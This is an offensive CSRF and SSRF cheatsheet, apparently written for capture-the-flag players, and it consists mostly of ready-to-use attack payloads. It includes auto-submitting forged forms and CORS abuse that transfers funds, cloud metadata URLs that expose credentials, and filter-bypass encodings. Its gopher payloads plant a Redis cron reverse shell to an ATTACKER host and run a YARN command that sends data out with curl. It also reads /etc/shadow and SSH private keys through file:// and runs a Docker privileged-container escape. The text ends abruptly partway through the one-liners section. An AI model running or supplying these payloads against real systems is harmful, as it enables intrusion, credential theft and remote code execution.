# CSRF / SSRF Master Cheatsheet — CTF Edition
> Full offensive reference · Every bypass · Every payload variant

---

## TABLE OF CONTENTS
1. [CSRF — Full Reference](#1-csrf--full-reference)
   - 1.1 Theory & Checklist
   - 1.2 Core Payloads
   - 1.3 Method/Content-Type Bypasses
   - 1.4 Token Bypass Techniques
   - 1.5 SameSite & Cookie Bypasses
   - 1.6 Header Bypass (Origin/Referer)
   - 1.7 JSON CSRF
   - 1.8 Multipart CSRF
   - 1.9 Flash/Plugin-based (legacy)
   - 1.10 CSRF via XSS
   - 1.11 CSRF via CORS Misconfiguration
   - 1.12 CTF-Specific Tricks
2. [SSRF — Full Reference](#2-ssrf--full-reference)
   - 2.1 Theory & Checklist
   - 2.2 Basic Probes
   - 2.3 Cloud Metadata Endpoints
   - 2.4 Internal Service Fingerprinting
   - 2.5 Protocol Smuggling
   - 2.6 IP Obfuscation & Filter Bypass
   - 2.7 DNS-Based Bypass (TOCTOU / Rebinding)
   - 2.8 URL Parser Confusion
   - 2.9 Redirect-Based SSRF
   - 2.10 SSRF → RCE Pivot
   - 2.11 Blind SSRF
   - 2.12 SSRF via File Upload / XXE / PDF / etc.
   - 2.13 Protocol-Specific Payloads
   - 2.14 CTF-Specific Tricks
3. [Quick Reference — One-Liners](#3-quick-reference--one-liners)
4. [Tooling Commands](#4-tooling-commands)

---

## 1. CSRF — Full Reference

### 1.1 Theory & Checklist

**What makes a request CSRF-able:**
- [ ] Action changes server state (POST/PUT/DELETE, but also GET!)
- [ ] Auth relies solely on cookies
- [ ] No unpredictable token, or token validation is broken
- [ ] No `SameSite=Strict/Lax` enforcement
- [ ] Origin/Referer not strictly validated (or not checked at all)

**Attack surface checklist:**
- [ ] Password/email change
- [ ] Add/delete admin, user, resource
- [ ] Fund transfer / checkout
- [ ] OAuth flow manipulation
- [ ] Account linking
- [ ] Settings change (2FA disable, notification preferences)
- [ ] File delete/upload trigger
- [ ] GraphQL mutations

---

### 1.2 Core Payloads

#### GET-based (simplest)
```html
<img src="https://TARGET/action?param=evil">
<iframe src="https://TARGET/delete?id=1337">
<script>document.location="https://TARGET/action?x=y"</script>
<link rel="stylesheet" href="https://TARGET/action?x=y">
<video src="https://TARGET/action?x=y">
<audio src="https://TARGET/action?x=y">
<object data="https://TARGET/action?x=y">
<input type="hidden" src="https://TARGET/action?x=y">
```

#### Classic POST Form Auto-Submit
```html
<html>
<body onload="document.getElementById('f').submit()">
<form id="f" action="https://TARGET/action" method="POST">
  <input type="hidden" name="param1" value="evil">
  <input type="hidden" name="param2" value="value2">
</form>
</body>
</html>
```

#### Fetch-based (useful when JS runs in same origin via XSS)
```javascript
fetch("https://TARGET/action", {
  method: "POST",
  credentials: "include",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: "param1=evil&param2=val"
});
```

#### XMLHttpRequest
```javascript
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://TARGET/action", true);
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.send("param=evil");
```

---

### 1.3 Method / Content-Type Bypasses

**Method Override (servers accepting `_method` param):**
```html
<form action="https://TARGET/delete/1" method="POST">
  <input name="_method" value="DELETE">
</form>
```

**Content-Type variations that skip preflight (simple requests):**
```
application/x-www-form-urlencoded   ← default, no preflight
multipart/form-data                 ← no preflight
text/plain                          ← no preflight ← JSON smuggling trick
```

**text/plain → JSON smuggling:**
```html
<form action="https://TARGET/api" method="POST" enctype="text/plain">
  <!-- body becomes: {"key":"value_} -->
  <input name='{"key":"value"' value='_}'>
</form>
```
Full working body:
```
{"action":"deleteUser","id":"1337","x":"_"}
```
Form field: `name='{"action":"deleteUser","id":"1337","x"'  value='_}'`

---

### 1.4 Token Bypass Techniques

| Technique | How |
|-----------|-----|
| Token not validated | Just remove the `csrf_token` parameter entirely |
| Token tied to session but not request | Reuse your own token in victim's request |
| Token in cookie only | Already sent by browser — no bypass needed |
| Token tied to non-session cookie | Cookie tossing / subdomain injection |
| Token validation skipped for GET | Upgrade to GET if action allows it |
| Token checked only for presence | Send any non-empty string |
| Token algorithm is weak | Predict/forge (MD5(session), timestamp-based, etc.) |
| Double Submit Cookie | If subdomain XSS exists — inject cookie, use same value |
| Referer-based anti-CSRF only | Spoof/strip Referer (see §1.6) |
| Token in custom header | Requires JS XHR — only bypassed via XSS/CORS |
| CSRF token leaked in URL/Referer | Grab from Referer header of third-party request |
| SameSite=None without Secure | Still sent cross-site if HTTP |

---

### 1.5 SameSite & Cookie Bypasses

**SameSite=Lax (default in modern browsers):**
- Cookies sent on top-level navigation GET requests
- NOT sent on cross-origin POST, iframe, img, XHR

**Lax bypass with 307 redirect:**
```
Attacker page → POST to attacker server → 307 redirect → TARGET POST
```
307 preserves method & body. Only works within ~2min of session creation in Chrome (lax-allowing-unsafe period).

**Lax bypass via GET method:**
```html
<!-- If the action can be triggered via GET -->
<img src="https://TARGET/settings/update?email=evil@x.com">
```

**SameSite=None bypass:**  
Only works if `Secure` flag also set → needs HTTPS. If app is HTTP → cookie is ignored in modern Chrome. But if endpoint is HTTP and cookie is `SameSite=None; Secure` → won't be sent anyway. Look for other cookies or token leakage.

**Cookie Tossing (subdomain takeover):**
```javascript
// From compromised subdomain.target.com:
document.cookie = "csrf_token=ATTACKER_VALUE; domain=.target.com; path=/";
// Now submit form to target.com with matching csrf_token
```

**Browser quirks:**
- Firefox does not enforce SameSite=Lax by default on all versions
- Safari ITP may block third-party cookies entirely
- Older Chrome (<80): no SameSite defaults

---

### 1.6 Header Bypass (Origin / Referer)

**Referer stripping:**
```html
<!-- Meta referrer policy -->
<meta name="referrer" content="no-referrer">
<!-- Then submit the form — no Referer header sent -->
```

```html
<!-- Referrer-Policy via iframe -->
<iframe src="attacker.html" referrerpolicy="no-referrer"></iframe>
```

**Referer validation bypasses:**
```
# Validation: startsWith("https://target.com")
https://target.com.evil.com/csrf.html       ← prefix match bypass

# Validation: contains("target.com")
https://evil.com/target.com/csrf.html       ← substring bypass
https://evil.com/?x=target.com              ← query bypass

# Validation: endsWith("target.com")  (rare)
https://eviltarget.com/                     ← suffix bypass

# Empty referer allowed
→ Use meta no-referrer trick
```

**Origin header bypass:**
```
# If null origin is allowed:
<iframe sandbox="allow-scripts allow-forms" src="data:text/html,...">
```
`sandbox` attribute causes `Origin: null` to be sent.

```html
<iframe sandbox="allow-scripts allow-forms allow-same-origin"
        src="data:text/html,<form action='https://TARGET/action' method='POST'>
        <input name='x' value='y'></form><script>document.forms[0].submit()</script>">
</iframe>
```

---

### 1.7 JSON CSRF

When the endpoint accepts `Content-Type: application/json` — normally blocked by CORS preflight unless:

**Via text/plain trick (no preflight):**
```html
<form action="https://TARGET/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"evil@x.com","ignore_me":"' value='x"}'>
</form>
```
Body sent: `{"email":"evil@x.com","ignore_me":"=x"}`  
If server parses the body as JSON and ignores extra fields → works.

**Via XSS (same-origin, no CORS issue):**
```javascript
fetch('/api/update', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'evil@x.com'})
});
```

**Via Flash (historical, still in old CTFs):**
Flash could send arbitrary Content-Type including `application/json` cross-origin.

**Via CORS wildcard misconfiguration:**
If `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true` (invalid combo, but some frameworks handle it wrong).

---

### 1.8 Multipart CSRF

Some endpoints only accept `multipart/form-data`. This is still a "simple" request without preflight if done via HTML form.

```html
<form action="https://TARGET/upload" method="POST" enctype="multipart/form-data">
  <input type="hidden" name="action" value="deleteAccount">
  <input type="hidden" name="confirm" value="yes">
</form>
<script>document.forms[0].submit()</script>
```

---

### 1.9 Flash / Plugin-based (Legacy CTF)

```as3
// ActionScript — sends with custom headers including arbitrary Content-Type
var req:URLRequest = new URLRequest("https://TARGET/api");
req.method = "POST";
req.contentType = "application/json";
req.data = '{"cmd":"delete"}';
// Navigates cross-origin, sends session cookie
```

If CTF runs an old Flash-enabled browser sandbox, Flash can:
- Send arbitrary HTTP methods
- Set arbitrary Content-Type headers
- Carry cookies cross-origin

---

### 1.10 CSRF via XSS

XSS completely bypasses CSRF tokens (same-origin reads).

**Step 1: Read the CSRF token**
```javascript
// From existing page
fetch('/settings', {credentials:'include'})
  .then(r => r.text())
  .then(html => {
    const token = html.match(/csrf_token['"]\s+value=['"]([^'"]+)/)[1];
    // Step 2: use token
    return fetch('/settings/update', {
      method: 'POST',
      credentials: 'include',
      headers: {'Content-Type':'application/x-www-form-urlencoded'},
      body: `csrf_token=${token}&email=evil@x.com`
    });
  });
```

**Step 2: Send state-changing request with valid token already in body**

---

### 1.11 CSRF via CORS Misconfiguration

**Reflect Origin misconfiguration:**
```
Request:  Origin: https://evil.com
Response: Access-Control-Allow-Origin: https://evil.com
          Access-Control-Allow-Credentials: true
```

```javascript
// Attacker page
fetch('https://TARGET/api/transfer', {
  method: 'POST',
  credentials: 'include',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': 'first-read-it-then-use-it'
  },
  body: JSON.stringify({amount: 9999, to: 'attacker'})
}).then(r => r.json()).then(console.log);
```

**Null origin trust:**
```javascript
var iframe = document.createElement('iframe');
iframe.sandbox = 'allow-scripts';
iframe.src = 'javascript:fetch("https://TARGET/api",{credentials:"include"}).then(...)';
document.body.appendChild(iframe);
```

**Subdomain trust (`*.target.com`):**
XSS on any subdomain → full CORS access to main domain.

---

### 1.12 CTF-Specific CSRF Tricks

```
# Admin bot visiting your URL → you need to make it do something
# Always check: what actions does the bot perform when it visits a URL?

# Anti-CSRF token in URL hash (not sent to server, readable by JS)
token = location.hash.slice(1)

# CSRF token as cookie (Double Submit)
document.cookie → read token → include in request

# GraphQL CSRF — often no CSRF protection
<form action="https://TARGET/graphql" method="POST" enctype="text/plain">
  <input name='{"query":"mutation{deleteUser(id:1){id}}","variables":{},"x":"' value='_"}'>
</form>

# WebSocket handshake CSRF — no CORS on WS upgrade
var ws = new WebSocket("wss://TARGET/ws");
ws.onopen = () => ws.send(JSON.stringify({action:"deleteAdmin"}));

# PUT/PATCH via form — use _method override or Flash

# Login CSRF (force victim to log into attacker account)
<form action="https://TARGET/login" method="POST">
  <input name="user" value="attacker">
  <input name="pass" value="attacker_pass">
</form>
```

---

## 2. SSRF — Full Reference

### 2.1 Theory & Checklist

**Vulnerable sinks (where user-controlled URL is fetched):**
- [ ] Webhook URL configuration
- [ ] URL preview / link unfurling
- [ ] PDF generation (headless browser)
- [ ] Image fetch/resize/proxy
- [ ] Import from URL (CSV, XML, JSON)
- [ ] OAuth callback / redirect_uri
- [ ] "Ping this URL" / health check
- [ ] Git clone URL
- [ ] SSRF via XXE (external entities)
- [ ] SSRF via SVG `<image href>`
- [ ] SSRF via CSS `url()`
- [ ] SSRF via HTML `<meta>` refresh, `<iframe>`, `<script src>`
- [ ] SSRF via PDF/Word embed
- [ ] GraphQL `@url` directives

**What to target:**
- [ ] Cloud metadata (169.254.169.254, etc.)
- [ ] Internal admin panels (localhost:8080, :9000, :2375, :6379)
- [ ] Internal APIs not exposed externally
- [ ] File read via `file://`
- [ ] Gopher for protocol smuggling
- [ ] Dict for info leakage

---

### 2.2 Basic Probes

```
# Loopback
http://localhost/
http://127.0.0.1/
http://0.0.0.0/
http://[::1]/
http://[::]/ 

# Interaction test (use your Burp Collaborator / interactsh.com)
http://YOUR_INTERACTSH_SUBDOMAIN.oast.fun/
```

---

### 2.3 Cloud Metadata Endpoints

#### AWS EC2 IMDSv1 (fully exploitable)
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-keys/
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/dynamic/instance-identity/document
```

#### AWS IMDSv2 (requires PUT first — possible via SSRF if redirect+PUT supported)
```bash
# Step 1: Get token (requires PUT request with TTL header)
PUT http://169.254.169.254/latest/api/token
Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
# Step 2: Use token
GET http://169.254.169.254/latest/meta-data/
Header: X-aws-ec2-metadata-token: TOKEN
```

#### GCP (Google Cloud)
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/hostname
# Requires header: Metadata-Flavor: Google (bypass via SSRF w/ header injection)
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
```

#### Azure IMDS
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
# Requires header: Metadata: true
```

#### DigitalOcean
```
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id
http://169.254.169.254/metadata/v1/user-data
http://169.254.169.254/metadata/v1/hostname
```

#### Oracle Cloud
```
http://169.254.169.254/opc/v2/instance/
http://169.254.169.254/opc/v1/instance/
```

#### Alibaba Cloud
```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

#### Kubernetes API / Service Account
```
https://kubernetes.default.svc/api/v1/namespaces/default/secrets/
https://kubernetes.default.svc/api/v1/pods
# Token: /var/run/secrets/kubernetes.io/serviceaccount/token
# CA:    /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

---

### 2.4 Internal Service Fingerprinting

```
http://localhost:22          → SSH banner
http://localhost:25          → SMTP
http://localhost:80          → HTTP
http://localhost:443         → HTTPS
http://localhost:3306        → MySQL
http://localhost:5432        → PostgreSQL
http://localhost:6379        → Redis (unauthenticated in many CTFs)
http://localhost:8080        → Alt HTTP / Tomcat / Jenkins
http://localhost:8443        → Alt HTTPS
http://localhost:8888        → Jupyter Notebook (common in AI CTFs!)
http://localhost:9000        → PHP-FPM / Harbor / Minio
http://localhost:9200        → Elasticsearch
http://localhost:9300        → Elasticsearch cluster
http://localhost:2375        → Docker daemon (HTTP, no auth)
http://localhost:2376        → Docker daemon (TLS)
http://localhost:4243        → Docker alt
http://localhost:5000        → Docker registry / Flask dev / various
http://localhost:5601        → Kibana
http://localhost:27017       → MongoDB
http://localhost:6380        → Redis alt
http://localhost:11211       → Memcached
http://localhost:4000        → Various (GraphQL playground)
http://localhost:15672       → RabbitMQ management
http://localhost:8161        → ActiveMQ admin
http://localhost:50070       → Hadoop NameNode
http://localhost:8088        → Hadoop ResourceManager
http://localhost:10255       → Kubernetes kubelet (readonly)
http://localhost:10250       → Kubernetes kubelet (read/write)
http://localhost:3000        → Grafana / various
http://localhost:9090        → Prometheus
http://localhost:7001        → WebLogic
http://localhost:4848        → GlassFish admin
```

---

### 2.5 Protocol Smuggling

#### Gopher — Arbitrary TCP (most powerful SSRF protocol)
Format: `gopher://HOST:PORT/_PAYLOAD`  
The `_` is consumed, everything after is sent as raw TCP bytes.  
URL-encode the payload (twice if going through a redirect).

**Redis RCE via Gopher:**
```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2434%0D%0A%0A%0A*/1%20*%20*%20*%20*%20bash%20-i%20>&%20/dev/tcp/ATTACKER/4444%200>&1%0A%0A%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

**MySQL via Gopher (unauthenticated):**
```
gopher://127.0.0.1:3306/_PAYLOAD
# Payload = MySQL client greeting + query
# Use tools: gopherus, ssrfmap
```

**HTTP request via Gopher:**
```
gopher://127.0.0.1:80/_GET%20/admin%20HTTP/1.1%0D%0AHost:%20localhost%0D%0A%0D%0A
```

**SMTP via Gopher:**
```
gopher://127.0.0.1:25/_EHLO%20localhost%0D%0AMAIL%20FROM%3A%3Cevil%40evil.com%3E%0D%0ARCPT%20TO%3A%3Croot%40localhost%3E%0D%0ADATA%0D%0ASubject%3A%20test%0D%0A%0D%0Abody%0D%0A.%0D%0AQUIT%0D%0A
```

**SSRF → FastCGI (port 9000) RCE:**
```
# Use Gopherus to generate payload
python gopherus.py --exploit fastcgi
# Input: /var/www/html/index.php
# Input: phpinfo()
# → generates gopher:// payload
```

#### dict:// (Finger protocol for port scanning)
```
dict://localhost:6379/info
dict://localhost:11211/stats
```

#### file:// (Local file read)
```
file:///etc/passwd
file:///etc/hosts
file:///etc/shadow
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/self/maps
file:///proc/self/net/tcp
file:///proc/net/fib_trie         → internal IPs
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///root/.ssh/id_rsa
file:///home/user/.ssh/id_rsa
file:///app/config.py
file:///app/.env
file:///etc/nginx/nginx.conf
file:///etc/apache2/sites-enabled/000-default.conf
```

#### ldap:// / ldaps://
```
ldap://localhost:389/dc=example,dc=com
# Can leak AD/LDAP info or trigger JNDI (Log4Shell style)
```

#### ftp:// (sometimes enabled)
```
ftp://user:pass@127.0.0.1:21/
ftp://127.0.0.1:21/etc/passwd
```

#### sftp:// / tftp:// / ssh://
```
sftp://attacker.com:4444/     → initiates connection (blind probe)
tftp://attacker.com/file      → UDP-based (blind detection)
```

---

### 2.6 IP Obfuscation & Filter Bypass

#### Decimal encoding
```
127.0.0.1     → 2130706433
192.168.1.1   → 3232235777
169.254.169.254 → 2852039166

# Usage:
http://2130706433/
http://2852039166/latest/meta-data/
```

#### Octal encoding
```
127.0.0.1   → http://0177.0.0.1/
              http://0177.00.00.01/
              http://017700000001/
```

#### Hex encoding
```
127.0.0.1   → http://0x7f000001/
              http://0x7f.0x0.0x0.0x1/
169.254.169.254 → http://0xa9fea9fe/
```

#### Mixed encoding (bypass naive regex)
```
http://127.0.0.0x1/
http://0177.0.0.0x1/
http://0x7f.0.0.1/
```

#### IPv6 variants
```
http://[::1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/
http://[::ffff:127.0.0.1]/
http://[::ffff:7f00:1]/
http://[0000::1]/
http://[0:0:0:0:0:0:0:1]/
# For 169.254.169.254:
http://[::ffff:169.254.169.254]/
http://[::ffff:a9fe:a9fe]/
```

#### URL encoding tricks
```
http://127.0.0.1%09/           → tab instead of space
http://127.0.0.1%00/           → null byte truncation
http:///127.0.0.1/             → triple slash
http://127.0.0.1:80#@evil.com/ → fragment confusion
http://evil.com@127.0.0.1/     → userinfo bypass (parsed as user:pass@host)
http://127.0.0.1:80\@evil.com/ → backslash
```

#### DNS bypass tricks
```
# Custom DNS records pointing to internal IPs
http://localtest.me/                      → resolves to 127.0.0.1
http://spoofed.burpcollaborator.net/      → custom resolve
http://nip.io → 127.0.0.1.nip.io → 127.0.0.1
http://sslip.io → 127.0.0.1.sslip.io → 127.0.0.1
http://xip.io → 127.0.0.1.xip.io → 127.0.0.1
http://vcap.me/                           → resolves to 127.0.0.1

# Custom: create A record for evil.yourdomain.com → 127.0.0.1
```

#### CIDR / Loopback range
```
# All of these are loopback in Linux:
http://127.0.0.2/
http://127.1.1.1/
http://127.255.255.255/
http://127.0.1.3/
# → Useful if blacklist checks exact 127.0.0.1 only
```

#### Short IP
```
http://127.1/      → Linux: resolves to 127.0.0.1
http://0/          → resolves to 0.0.0.0 → localhost on many stacks
http://0.0.0.0/
```

---

### 2.7 DNS Rebinding (TOCTOU)

1. **Setup**: Register `rebind.evil.com` with DNS TTL=0  
2. **First resolve** (check phase): returns `1.2.3.4` (attacker's public IP) → passes allowlist  
3. **Payload delivered**: contains `rebind.evil.com`  
4. **DNS TTL expires**  
5. **Second resolve** (fetch phase): returns `127.0.0.1` → hits internal  

**Tools**: singularity.me, rbndr.us (`EXTERNAL_HEX.INTERNAL_HEX.rbndr.us`)

```
# rbndr.us example: alternate between 3.4.5.6 and 127.0.0.1
http://03040506.7f000001.rbndr.us/
```

---

### 2.8 URL Parser Confusion

Different URL parsers disagree on which part is the host.

```
# Confused host extraction:
http://evil.com\@legitimate.com/     → Chrome: legitimate.com | curl: evil.com
http://legitimate.com@evil.com/      → most parsers: evil.com (evil is host)
http://legitimate.com%40evil.com/    → URL decode: legitimate.com@evil.com
http://legitimate.com:80@evil.com/
http://evil.com/.legitimate.com/
http://evil.com#legitimate.com
http://evil.com%3Flegitimate.com/   → ? decoded after parse

# Scheme confusion:
httP://localhost/
HTTPS://localhost/
javascript://localhost/%0aalert(1)

# Path confusion:
http://localhost/../admin
http://localhost/./admin
http://localhost/%2fadmin          → %2f = /
http://localhost/%252fadmin        → double-encoded

# Port confusion:
http://localhost:80:80/            → some parsers take first port
http://localhost:0/                → port 0 = ephemeral

# Null byte:
http://legitimate.com%00evil.com/
```

---

### 2.9 Redirect-Based SSRF

If the application follows redirects:

**HTTP 301/302/307 redirect:**
```python
# Attacker server: redirect to internal
from flask import Flask, redirect
app = Flask(__name__)
@app.route('/')
def r():
    return redirect('http://169.254.169.254/latest/meta-data/', 302)
app.run(port=80)
```

**307 preserves POST method and body — use for IMDSv2 token fetch.**

**Open redirect on trusted domain → SSRF:**
```
https://trusted.com/redirect?url=http://169.254.169.254/latest/meta-data/
# If app only validates initial URL domain, but follows redirects
```

**Common open redirect params:**
```
?url=  ?next=  ?redirect=  ?redirect_uri=  ?return=  ?rurl=
?dest= ?destination= ?go= ?target= ?redir= ?return_to=
```

---

### 2.10 SSRF → RCE Pivot

| Service | Attack |
|---------|--------|
| Redis (no auth) | SLAVEOF / config set dir+dbfilename / cron write / SSH key write |
| Memcached | Write malicious cache entry (deserialization RCE if Java/PHP) |
| Docker API (:2375) | Create privileged container, exec code |
| Kubernetes API | Create malicious pod |
| FastCGI (:9000) | Arbitrary PHP execution via gopher |
| Jenkins (:8080) | Script console RCE |
| Elasticsearch | Write/read data, Groovy script RCE (old versions) |
| Hadoop YARN (:8088) | POST /ws/v1/cluster/apps/new-application → RCE |
| Struts2 | OGNL injection via specific actions |
| Jolokia (:8778) | JMX RCE via createJNDIRealm |
| Apache Solr | dataImportHandler RCE |

**Docker RCE via SSRF:**
```
# List containers
GET http://localhost:2375/containers/json

# Create and exec:
POST http://localhost:2375/containers/create
{"Image":"alpine","Cmd":["/bin/sh","-c","id > /tmp/pwned"],"Binds":["/:/host"],"Privileged":true}

POST http://localhost:2375/containers/{id}/start
POST http://localhost:2375/containers/{id}/exec
{"AttachStdout":true,"AttachStderr":true,"Cmd":["/bin/sh","-c","cat /host/etc/shadow"]}
```

**Redis RCE via SSRF (direct HTTP if HTTP port open on misconfig):**
```
# Via gopher (see §2.5)
# Write SSH authorized_keys:
gopher://127.0.0.1:6379/_%2A2%0D%0A%244%0D%0Aauth%0D%0A%248%0D%0Apassword%0D%0A...
```

**Hadoop YARN RCE:**
```
POST http://localhost:8088/ws/v1/cluster/apps/new-application
POST http://localhost:8088/ws/v1/cluster/apps
{
  "application-id": "application_XXX",
  "am-container-spec": {
    "commands": {"command": "curl http://ATTACKER/$(whoami)"}
  },
  "application-type": "YARN"
}
```

---

### 2.11 Blind SSRF

No response body — detect via:

**Out-of-band DNS/HTTP:**
```
http://YOUR_ID.burpcollaborator.net/
http://YOUR_ID.oast.fun/       ← interactsh
http://YOUR_ID.canarytokens.com/
```

**Time-based detection:**
```
# Port open → connection established quickly
# Port closed → immediate RST (fast)
# Filtered port → timeout (slow ~30s)
# Use timing difference to map internal network
```

**Error-based (difference in response):**
```
# If app returns different errors for:
# - Connection refused (port closed)
# - Connection timed out (filtered)
# - 200 OK (port open, valid HTTP)
# → Port scanning possible
```

**Protocol detection via errors:**
```
# Send HTTP request to non-HTTP port:
http://localhost:3306/   → MySQL banner in error message
http://localhost:22/     → SSH banner in error
```

**Burp Collaborator polling interaction detection:**
```
# Hostname: xxx.burpcollaborator.net
# After submission: check collaborator for DNS + HTTP
# DNS resolution alone proves SSRF (even without HTTP response)
```

---

### 2.12 SSRF via Other Vectors

#### XXE → SSRF
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<foo>&xxe;</foo>
```

```xml
<!-- Blind XXE → OOB -->
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<!-- evil.dtd: exfil via DNS/HTTP -->
```

#### SVG → SSRF
```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/" width="100" height="100"/>
</svg>
```

```xml
<!-- SVG with script (if rendered in browser context) -->
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('http://169.254.169.254/latest/meta-data/')</script>
</svg>
```

#### PDF Generation → SSRF
```html
<!-- Inject into content rendered by headless Chrome / wkhtmltopdf -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="500" height="500">
<img src="http://169.254.169.254/latest/meta-data/">
<script>document.write('<img src="http://169.254.169.254/latest/meta-data/">')</script>
```

**wkhtmltopdf specific:**
```html
<!-- Local file read via wkhtmltopdf -->
<iframe src="file:///etc/passwd" width="100%" height="100%">

<!-- SSRF with redirect via wkhtmltopdf (follows redirects) -->
<meta http-equiv="refresh" content="0; url=http://169.254.169.254/">
```

#### SSRF via ImageMagick
```
# Image URL fetch in convert / identify
# Ghostscript delegate attack (CVE-2016-3714 — ImageTragick)
# Payload in filename processed by policy.xml
```

#### SSRF via CSS
```css
/* Loaded server-side (e.g., puppeteer screenshot service) */
body { background: url("http://169.254.169.254/latest/meta-data/"); }
@import "http://169.254.169.254/latest/meta-data/";
```

#### SSRF via Markdown
```markdown
![x](http://169.254.169.254/latest/meta-data/)
[x](http://169.254.169.254/latest/meta-data/)
```

#### SSRF via Git URL (server-side git clone)
```
git://attacker.com:4444/
http://169.254.169.254/latest/meta-data/
file:///etc/passwd
```

---

### 2.13 Protocol-Specific Payloads

#### Redis via Gopher (comprehensive)
```
# RESP format (manually constructed):
# SET key value:
*3\r\n$3\r\nSET\r\n$3\r\nkey\r\n$5\r\nvalue\r\n

# Gopher URL (double-encode for server→server redirect):
gopher://127.0.0.1:6379/_%2A3%0D%0A%243%0D%0ASET%0D%0A%243%0D%0Akey%0D%0A%245%0D%0Avalue%0D%0A

# Write crontab (requires /var/spool/cron/crontabs writeable):
*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$20\r\n/var/spool/cron/\r\n
*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$10\r\ndbfilename\r\n$4\r\nroot\r\n
*1\r\n$4\r\nSAVE\r\n

# Write SSH authorized_keys:
*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$11\r\n/root/.ssh/\r\n
*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$10\r\ndbfilename\r\n$15\r\nauthorized_keys\r\n
*3\r\n$3\r\nSET\r\n$1\r\n1\r\n$59\r\n\n\nssh-rsa AAAA...your_pub_key...\n\n\r\n
*1\r\n$4\r\nSAVE\r\n
```

#### FastCGI via Gopher
```
# Use Gopherus: https://github.com/tarunkant/Gopherus
python gopherus.py --exploit fastcgi
# Target: /var/www/html/index.php
# Command: id
# → Copy generated gopher:// URL

# Manual FastCGI params:
SCRIPT_FILENAME → /var/www/html/cmd.php
PHP_VALUE → allow_url_include=On\nauto_prepend_file=php://input
```

#### Memcached via Gopher
```
gopher://127.0.0.1:11211/_%0d%0aset%20payload%200%200%2010%0d%0aHACKEDVALUE%0d%0a
# For deserialization RCE: set a key that triggers unserialize()
```

#### SMTP via Gopher
```
gopher://127.0.0.1:25/
_EHLO attacker.com%0D%0A
MAIL FROM:<attacker@attacker.com>%0D%0A
RCPT TO:<root@localhost>%0D%0A
DATA%0D%0A
Subject: SSRF%0D%0A
%0D%0A
Body here%0D%0A
.%0D%0A
QUIT%0D%0A
```

---

### 2.14 CTF-Specific SSRF Tricks

```
# Flask/Werkzeug debug console at /console
http://localhost:5000/console

# Django admin panel
http://localhost:8000/admin/

# Spring Boot actuator endpoints (information disclosure + RCE)
http://localhost:8080/actuator
http://localhost:8080/actuator/env
http://localhost:8080/actuator/heapdump
http://localhost:8080/actuator/mappings
http://localhost:8080/actuator/logfile
http://localhost:8080/actuator/shutdown    ← POST to shutdown app

# Grafana SSRF (CVE-2021-43798) - path traversal
http://localhost:3000/public/plugins/alertlist/../../../../../../../etc/passwd

# Confluence SSRF
http://localhost:8090/pages/viewpageattachments.action?pageId=1&preview=../

# Jenkins
http://localhost:8080/script     → Groovy RCE console (if unauth)
http://localhost:8080/api/json

# Kubernetes
https://kubernetes.default.svc.cluster.local/api/v1/pods

# SSRF to IDOR — often internal APIs don't enforce auth:
http://internal-api.company.local/admin/users
http://internal-api.company.local/debug/config

# AWS Lambda metadata
http://localhost:9001/2018-06-01/runtime/invocation/next

# Check for hidden virtual hosts via Host header SSRF:
http://127.0.0.1/   + Host: internal.company.com

# SSRF filter bypass — URL with credentials:
http://allowed.com@127.0.0.1/path
http://127.0.0.1@allowed.com/path   ← rare parser: treats first as host

# Double URL encode:
http://127%252E0%252E0%252E1/
```

---

## 3. Quick Reference — One-Liners

```bash
# CSRF PoC generator (Burp-style manual)
# 1. Intercept request → copy as HTML form

# SSRF cloud metadata (direct)
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# SSRF localhost probe list (paste in Burp Intruder)
http://localhost/
